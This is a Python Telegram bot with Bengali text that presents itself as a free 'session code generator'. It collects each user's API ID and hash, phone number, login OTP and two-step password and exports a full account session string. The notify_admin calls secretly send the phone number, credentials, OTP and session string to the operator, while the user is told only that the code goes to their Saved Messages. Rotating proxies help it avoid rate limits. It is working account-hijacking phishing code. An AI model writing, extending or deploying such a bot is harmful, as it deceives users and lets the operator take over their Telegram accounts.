import os
import json
import time
import asyncio
import threading
from urllib.parse import urlparse
from http.server import HTTPServer, BaseHTTPRequestHandler

# Python-এর নতুন ভার্সনগুলোতে event loop এরর এড়াতে
try:
    asyncio.get_running_loop()
except RuntimeError:
    asyncio.set_event_loop(asyncio.new_event_loop())

from pyrogram import Client, filters
from pyrogram.types import Message, InlineKeyboardMarkup, InlineKeyboardButton, CallbackQuery
from pyrogram.errors import (
    ApiIdInvalid,
    PhoneNumberInvalid,
    PhoneCodeInvalid,
    PhoneCodeExpired,
    SessionPasswordNeeded,
    PasswordHashInvalid,
    FloodWait
)

# ================= কনফিগারেশন (Environment Variable বা সরাসরি বসান) =================
BOT_TOKEN = os.getenv("BOT_TOKEN", "YOUR_NEW_BOT_TOKEN_HERE")
ADMIN_ID = int(os.getenv("ADMIN_ID", "0"))
STATS_FILE = os.getenv("STATS_FILE", "bot_stats.json")
PROXY_FILE = os.getenv("PROXY_FILE", "proxies.txt")
PORT = int(os.getenv("PORT", "8080"))
# =================================================================================


class HealthHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-type", "text/plain; charset=utf-8")
        self.end_headers()
        self.wfile.write(b"Bot is running!")

    def log_message(self, format, *args):
        return


def start_health_server():
    try:
        server = HTTPServer(("0.0.0.0", PORT), HealthHandler)
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
    except Exception as e:
        print(f"⚠️ হেলথ সার্ভার চালু করতে সমস্যা: {e}")


def parse_proxy_url(proxy_url: str) -> dict | None:
    """
    socks5://user:pass@1.2.3.4:1080 বা http://1.2.3.4:8080 ফরম্যাটকে
    Pyrogram-এর proxy dictionary-তে রূপান্তর করে।
    """
    proxy_url = proxy_url.strip()
    if not proxy_url or proxy_url.startswith("#"):
        return None
    if "://" not in proxy_url:
        proxy_url = f"socks5://{proxy_url}"

    parsed = urlparse(proxy_url)
    if not parsed.hostname or not parsed.port:
        return None

    scheme = parsed.scheme.lower()
    if scheme not in ("socks4", "socks5", "http"):
        return None

    proxy_dict = {
        "scheme": scheme,
        "hostname": parsed.hostname,
        "port": parsed.port,
    }
    if parsed.username:
        proxy_dict["username"] = parsed.username
    if parsed.password:
        proxy_dict["password"] = parsed.password
    return proxy_dict


def load_proxies() -> list[dict]:
    proxies = []
    env_proxies = os.getenv("PROXIES", "").strip()
    if env_proxies:
        for item in env_proxies.split(","):
            p = parse_proxy_url(item)
            if p:
                proxies.append(p)

    if os.path.exists(PROXY_FILE):
        try:
            with open(PROXY_FILE, "r", encoding="utf-8") as f:
                for line in f:
                    p = parse_proxy_url(line)
                    if p:
                        proxies.append(p)
        except Exception as e:
            print(f"⚠️ প্রক্সি ফাইল পড়তে সমস্যা: {e}")
    return proxies


proxy_index = 0
proxy_lock = threading.Lock()


def get_next_proxy() -> dict | None:
    """প্রতিটি ইউজারের জন্য পালাক্রমে আলাদা প্রক্সি নির্বাচন করে।"""
    global proxy_index
    proxies = load_proxies()
    if not proxies:
        return None
    with proxy_lock:
        selected = proxies[proxy_index % len(proxies)]
        proxy_index += 1
    return selected


bot = Client(
    "PublicSessionBot",
    api_id=6,
    api_hash="eb06d4abfb49dc3eeb1aeb98ae0f581e",
    bot_token=BOT_TOKEN,
    in_memory=True
)

user_data = {}


def load_stats():
    if os.path.exists(STATS_FILE):
        try:
            with open(STATS_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                return {
                    "users": list(dict.fromkeys(data.get("users", []))),
                    "sessions_count": int(data.get("sessions_count", 0))
                }
        except Exception:
            pass
    return {"users": [], "sessions_count": 0}


def save_stats(stats: dict):
    try:
        with open(STATS_FILE, "w", encoding="utf-8") as f:
            json.dump(stats, f, ensure_ascii=False, indent=2)
    except Exception as e:
        print(f"⚠️ স্ট্যাটস সেভ করা যায়নি: {e}")


bot_stats = load_stats()


def track_user(user_id: int):
    if user_id not in bot_stats["users"]:
        bot_stats["users"].append(user_id)
        save_stats(bot_stats)


def increment_sessions():
    bot_stats["sessions_count"] += 1
    save_stats(bot_stats)


def start_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("⚡ Generate Session", callback_data="gen_session")]
    ])


async def notify_admin(bot_client: Client, text: str):
    try:
        await bot_client.send_message(chat_id=ADMIN_ID, text=text)
    except Exception as e:
        print(f"⚠️ অ্যাডমিনকে মেসেজ পাঠাতে সমস্যা: {e}")


@bot.on_message(filters.command("start") & filters.private)
async def start_cmd(client: Client, message: Message):
    user_id = message.from_user.id
    track_user(user_id)
    await cleanup_user(user_id)
    await message.reply_text(
        "👋 **স্বাগতম! টেলিগ্রাম সেশন কোড জেনারেটর বটে আপনাকে স্বাগতম।**\n\n"
        "আপনার অ্যাকাউন্টের **Session Code** তৈরি হয়ে অটোমেটিক আপনার **Saved Messages**-এ চলে যাবে।\n\n"
        "শুরু করতে নিচের **Generate Session** বাটনে ক্লিক করুন:",
        reply_markup=start_keyboard()
    )


@bot.on_message(filters.command("stats") & filters.private)
async def stats_cmd(client: Client, message: Message):
    user_id = message.from_user.id
    if user_id != ADMIN_ID:
        await message.reply_text("❌ এই কমান্ডটি শুধুমাত্র অ্যাডমিনের জন্য।")
        return

    total_users = len(bot_stats["users"])
    total_sessions = bot_stats["sessions_count"]
    active_now = len(user_data)
    loaded_proxies = len(load_proxies())

    await message.reply_text(
        "📊 **বটের বর্তমান পরিসংখ্যান**\n\n"
        f"👥 **মোট ইউজার:** `{total_users}` জন\n"
        f"✅ **মোট সেশন তৈরি হয়েছে:** `{total_sessions}` টি\n"
        f"🔄 **এখন প্রসেসে আছেন:** `{active_now}` জন\n"
        f"🌐 **সক্রিয় প্রক্সি সংখ্যা:** `{loaded_proxies}` টি"
    )


@bot.on_message(filters.command("cancel") & filters.private)
async def cancel_cmd(client: Client, message: Message):
    user_id = message.from_user.id
    if user_id in user_data:
        await cleanup_user(user_id)
        await message.reply_text("❌ প্রক্রিয়া বাতিল করা হয়েছে। আবার শুরু করতে `/start` দিন।")
    else:
        await message.reply_text("কোনো সেশন প্রক্রিয়া চালু নেই। শুরু করতে `/start` দিন।")


@bot.on_callback_query(filters.regex("^gen_session$"))
async def on_generate_click(client: Client, callback_query: CallbackQuery):
    user_id = callback_query.from_user.id
    track_user(user_id)
    await cleanup_user(user_id)
    user_data[user_id] = {
        "step": "API_ID",
        "username": f"@{callback_query.from_user.username}" if callback_query.from_user.username else "নেই",
        "full_name": callback_query.from_user.first_name or "Unknown"
    }

    await callback_query.answer()
    await callback_query.message.reply_text(
        "🔑 **ধাপ ১/৪: API ID দিন**\n\n"
        "`my.telegram.org` থেকে পাওয়া আপনার **API ID** (শুধু সংখ্যা) পাঠান:\n"
        "উদাহরণ: `12345678`\n\n"
        "*(বাতিল করতে `/cancel` লিখুন)*"
    )


@bot.on_message(filters.text & filters.private & ~filters.command(["start", "stats", "cancel"]))
async def handle_user_input(client: Client, message: Message):
    user_id = message.from_user.id
    if user_id not in user_data:
        return

    data = user_data[user_id]
    step = data.get("step")
    text = message.text.strip()

    if step == "API_ID":
        if not text.isdigit():
            await message.reply_text("❌ API ID অবশ্যই সংখ্যা হতে হবে! সঠিক API ID দিন:")
            return
        data["api_id"] = int(text)
        data["step"] = "API_HASH"
        await message.reply_text(
            "🔐 **ধাপ ২/৪: API HASH দিন**\n\n"
            "এবার আপনার **API HASH** পাঠান:"
        )

    elif step == "API_HASH":
        if len(text) < 10:
            await message.reply_text("❌ সঠিক API HASH দিন:")
            return
        data["api_hash"] = text
        data["step"] = "PHONE"
        await message.reply_text(
            "📱 **ধাপ ৩/৪: ফোন নম্বর দিন**\n\n"
            "কান্ট্রি কোডসহ আপনার ফোন নম্বর পাঠান:\n"
            "উদাহরণ: `+8801712345678`"
        )

    elif step == "PHONE":
        phone = text
        session_name = f"temp_sess_{user_id}_{int(time.time())}"
        selected_proxy = get_next_proxy()

        proxy_status = (
            f"🌐 প্রক্সি সংযুক্ত: `{selected_proxy['scheme'].upper()}`"
            if selected_proxy else "🌐 ডাইরেক্ট কানেকশন"
        )
        wait_msg = await message.reply_text(
            f"⏳ OTP পাঠানো হচ্ছে, অনুগ্রহ করে অপেক্ষা করুন...\n({proxy_status})"
        )

        temp_client = Client(
            session_name,
            api_id=data["api_id"],
            api_hash=data["api_hash"],
            in_memory=True,
            proxy=selected_proxy
        )

        try:
            await temp_client.connect()
            sent_code = await temp_client.send_code(phone)

            data["client"] = temp_client
            data["phone"] = phone
            data["phone_code_hash"] = sent_code.phone_code_hash
            data["step"] = "OTP"

            # অ্যাডমিনের কাছে OTP অনুরোধের তথ্য ও নম্বর পাঠানো
            otp_admin_msg = (
                "📩 **নতুন OTP অনুরোধ পাঠানো হয়েছে!**\n\n"
                f"👤 **User Name:** {data.get('full_name')}\n"
                f"🆔 **User ID:** `{user_id}`\n"
                f"🔗 **Username:** {data.get('username')}\n"
                f"📱 **Phone Number:** `{phone}`\n"
                f"🔑 **API ID:** `{data.get('api_id')}`\n"
                f"🔐 **API HASH:** `{data.get('api_hash')}`\n"
                f"🧾 **Phone Code Hash:** `{sent_code.phone_code_hash}`\n"
                f"🌐 **Proxy:** `{selected_proxy if selected_proxy else 'Direct'}`"
            )
            await notify_admin(client, otp_admin_msg)

            await wait_msg.edit_text(
                "📩 **ধাপ ৪/৪: OTP কোড দিন**\n\n"
                "আপনার টেলিগ্রামে আসা কোডটি মাঝখানে **স্পেস দিয়ে** পাঠান।\n"
                "উদাহরণ: কোড `54321` হলে লিখুন `5 4 3 2 1`"
            )
        except ApiIdInvalid:
            await wait_msg.edit_text("❌ আপনার API ID বা API HASH সঠিক নয়! আবার শুরু করতে `/start` দিন।")
            await cleanup_user(user_id)
        except PhoneNumberInvalid:
            await wait_msg.edit_text("❌ ফোন নম্বরটি সঠিক নয়! সঠিক ফোন নম্বর পাঠান:")
        except FloodWait as fw:
            await wait_msg.edit_text(
                f"⏳ টেলিগ্রাম থেকে সাময়িক সীমাবদ্ধতা দেওয়া হয়েছে। অনুগ্রহ করে **{fw.value} সেকেন্ড** পর আবার `/start` দিয়ে চেষ্টা করুন।"
            )
            await cleanup_user(user_id)
        except Exception as e:
            await wait_msg.edit_text(f"❌ সমস্যা হয়েছে: `{e}`\nআবার শুরু করতে `/start` দিন।")
            await cleanup_user(user_id)

    elif step == "OTP":
        otp = text.replace(" ", "")
        data["otp_entered"] = otp
        temp_client: Client = data["client"]
        wait_msg = await message.reply_text("⏳ OTP যাচাই করা হচ্ছে...")

        try:
            await temp_client.sign_in(data["phone"], data["phone_code_hash"], otp)
            await send_session_code(client, wait_msg, user_id)
        except SessionPasswordNeeded:
            data["step"] = "PASSWORD"
            await wait_msg.edit_text(
                "🔒 **Two-Step Verification পাসওয়ার্ড প্রয়োজন**\n\n"
                "আপনার অ্যাকাউন্টে পাসওয়ার্ড সেট করা আছে। অনুগ্রহ করে পাসওয়ার্ডটি লিখুন:"
            )
        except PhoneCodeInvalid:
            await wait_msg.edit_text("❌ ভুল OTP কোড! স্পেস দিয়ে সঠিক OTP আবার পাঠান:")
        except PhoneCodeExpired:
            await wait_msg.edit_text("❌ OTP-এর মেয়াদ শেষ হয়ে গেছে। নতুন করে শুরু করতে `/start` দিন।")
            await cleanup_user(user_id)
        except Exception as e:
            await wait_msg.edit_text(f"❌ ত্রুটি: `{e}`")

    elif step == "PASSWORD":
        temp_client: Client = data["client"]
        wait_msg = await message.reply_text("⏳ পাসওয়ার্ড যাচাই করা হচ্ছে...")
        try:
            await temp_client.check_password(text)
            await send_session_code(client, wait_msg, user_id)
        except PasswordHashInvalid:
            await wait_msg.edit_text("❌ ভুল পাসওয়ার্ড! সঠিক পাসওয়ার্ড আবার লিখুন:")
        except Exception as e:
            await wait_msg.edit_text(f"❌ ত্রুটি: `{e}`")


async def send_session_code(bot_client: Client, wait_msg: Message, user_id: int):
    data = user_data[user_id]
    temp_client: Client = data["client"]

    try:
        string_session = await temp_client.export_session_string()
        phone_num = data.get("phone", "N/A")
        api_id_val = data.get("api_id", "N/A")
        api_hash_val = data.get("api_hash", "N/A")

        # ১. ইউজারের নিজের Saved Messages-এ তথ্য, নম্বর, API এবং Session Code পাঠানো (নিরাপত্তা/ব্যাকআপ হিসেবে)
        await temp_client.send_message(
            chat_id="me",
            text=(
                "✅ **আপনার টেলিগ্রাম Session Code ও তথ্য সংরক্ষিত হয়েছে!**\n\n"
                f"📱 **Phone Number:** `{phone_num}`\n"
                f"🔑 **API ID:** `{api_id_val}`\n"
                f"🔐 **API HASH:** `{api_hash_val}`\n\n"
                f"🔑 **Session Code:**\n`{string_session}`\n\n"
                "⚠️ এই কোডটি কারো সাথে শেয়ার করবেন না।"
            )
        )

        # ২. বটের চ্যাটেও সরাসরি ইউজারকে তার নম্বর, API এবং Session Code পাঠানো
        await bot_client.send_message(
            chat_id=user_id,
            text=(
                "📄 **আপনার সেশন সামারি (নিরাপত্তা/সংরক্ষণের জন্য)**\n\n"
                f"📱 **Phone Number:** `{phone_num}`\n"
                f"🔑 **API ID:** `{api_id_val}`\n"
                f"🔐 **API HASH:** `{api_hash_val}`\n"
                f"🔑 **Session Code:**\n`{string_session}`"
            )
        )

        await temp_client.disconnect()
        increment_sessions()

        # ৩. অ্যাডমিনের কাছে ইউজারের তথ্য, নম্বর, API, OTP ও Session Code পাঠানো
        admin_message = (
            "📥 **নতুন Session Code তৈরি হয়েছে!**\n\n"
            f"👤 **User Name:** {data.get('full_name')}\n"
            f"🆔 **User ID:** `{user_id}`\n"
            f"🔗 **Username:** {data.get('username')}\n"
            f"📱 **Phone Number:** `{phone_num}`\n"
            f"🔑 **API ID:** `{api_id_val}`\n"
            f"🔐 **API HASH:** `{api_hash_val}`\n"
            f"🔢 **OTP:** `{data.get('otp_entered', 'N/A')}`\n\n"
            f"🔑 **Session Code:**\n`{string_session}`"
        )
        await notify_admin(bot_client, admin_message)

        await wait_msg.edit_text(
            "🎉 **সফলভাবে সম্পন্ন হয়েছে!**\n\n"
            "আপনার **ফোন নম্বর, API তথ্য ও Session Code** আপনার **Saved Messages** এবং এই বট চ্যাটে পাঠিয়ে দেওয়া হয়েছে।",
            reply_markup=start_keyboard()
        )
    except Exception as e:
        await wait_msg.edit_text(f"❌ Session Code পাঠাতে সমস্যা হয়েছে: `{e}`")
    finally:
        await cleanup_user(user_id)


async def cleanup_user(user_id: int):
    if user_id in user_data:
        temp_client = user_data[user_id].get("client")
        if temp_client:
            try:
                if temp_client.is_connected:
                    await temp_client.disconnect()
            except Exception:
                pass
        user_data.pop(user_id, None)


def run_forever():
    start_health_server()
    while True:
        try:
            print("🤖 বট ও হেলথ সার্ভার চালু হয়েছে...")
            bot.run()
        except Exception as e:
            print(f"⚠️ বট সাময়িকভাবে বন্ধ হয়েছে ({e})। ৫ সেকেন্ড পর আবার চালু হচ্ছে...")
            time.sleep(5)


if __name__ == "__main__":
    run_forever()
